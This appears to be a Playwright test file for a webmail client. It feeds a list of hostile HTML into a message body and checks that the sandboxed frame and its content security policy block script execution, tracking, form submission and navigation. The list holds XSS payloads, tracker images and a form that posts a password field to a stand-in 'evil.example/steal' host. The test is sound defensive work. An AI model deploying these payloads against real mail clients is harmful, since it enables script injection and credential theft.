import { expect, test } from "@playwright/test";
import { mockApi } from "./mock-api";

/**
 * Second layer (ADR-028): even if hostile HTML got past the server's sanitiser (ADR-025), the sandboxed frame and its
 * CSP must neutralise it. The mock serves this HTML as a message body.
 */
const HOSTILE = [
  `<script>parent.__pwned = 1; top.document.title = "pwned";</script>`,
  `<img src="x" onerror="parent.__pwned2 = 1">`,
  `<img src="https://tracker.example/open.gif" alt="tracker">`,
  `<div style="background:url(https://tracker.example/bg.gif)">bg</div>`,
  `<form action="https://evil.example/steal" method="post"><input name="pw" value="x"><button id="go">Pošlji</button></form>`,
  `<iframe src="https://evil.example/frame"></iframe>`,
  `<a id="link" href="https://example.org/page">povezava</a>`,
  `<a id="self" href="https://evil.example/self" target="_self">v okvirju</a>`,
  `<a id="leak" href="https://evil.example/leak" referrerpolicy="unsafe-url" target="_top">referer</a>`,
  `<meta http-equiv="refresh" content="0;url=https://evil.example/">`,
].join("\n");

test("hostile HTML cannot run, phone home, submit or navigate", async ({ page, isMobile }) => {
  test.skip(isMobile, "layout-independent");
  await mockApi(page, { htmlOverride: HOSTILE });
  // Requests the frame attempts: each must be stopped by the CSP before the network, none may get a response.
  const attempted: string[] = [];
  const answered: string[] = [];
  const blocked: string[] = [];
  page.on("request", (r) => new URL(r.url()).hostname.endsWith(".example") && attempted.push(r.url()));
  page.on("response", (r) => new URL(r.url()).hostname.endsWith(".example") && answered.push(r.url()));
  page.on("requestfailed", (r) => r.failure()?.errorText === "csp" && new URL(r.url()).hostname.endsWith(".example") && blocked.push(r.url()));
  await page.goto("/mail/inbox");
  await page.getByRole("list", { name: "Prejeto" }).getByRole("listitem").first().getByRole("link").click();
  const iframe = page.locator('iframe[title^="Vsebina sporočila"]');
  await expect(iframe).toHaveAttribute("sandbox", "allow-same-origin allow-popups allow-popups-to-escape-sandbox");
  const frame = page.frameLocator('iframe[title^="Vsebina sporočila"]');
  await expect(frame.getByText("povezava")).toBeVisible();

  await frame.locator("#go").click();
  await page.waitForTimeout(500);

  expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
  expect(await page.evaluate(() => (window as unknown as { __pwned2?: number }).__pwned2)).toBeUndefined();
  expect(await page.title()).not.toBe("pwned");
  expect(attempted.length).toBeGreaterThan(0); // the tracker images were really tried
  expect(answered).toEqual([]);
  expect(blocked.sort()).toEqual(attempted.sort());
  await expect(page).toHaveURL(/\/mail\/inbox\?thread=/);
  await expect(frame.locator("#link")).toHaveAttribute("href", "https://example.org/page");

  // Links are forced to a new tab without opener or referrer, whatever the mail asked for.
  for (const id of ["#link", "#self", "#leak"]) {
    await expect(frame.locator(id)).toHaveAttribute("target", "_blank");
    await expect(frame.locator(id)).toHaveAttribute("rel", "noopener noreferrer nofollow");
  }
  await expect(frame.locator("#leak")).not.toHaveAttribute("referrerpolicy", /.*/);
  // A click on the former _self link opens a new tab; the reading pane keeps the message.
  const popup = page.waitForEvent("popup");
  await frame.locator("#self").click();
  await (await popup).close();
  await expect(frame.getByText("povezava")).toBeVisible();
});
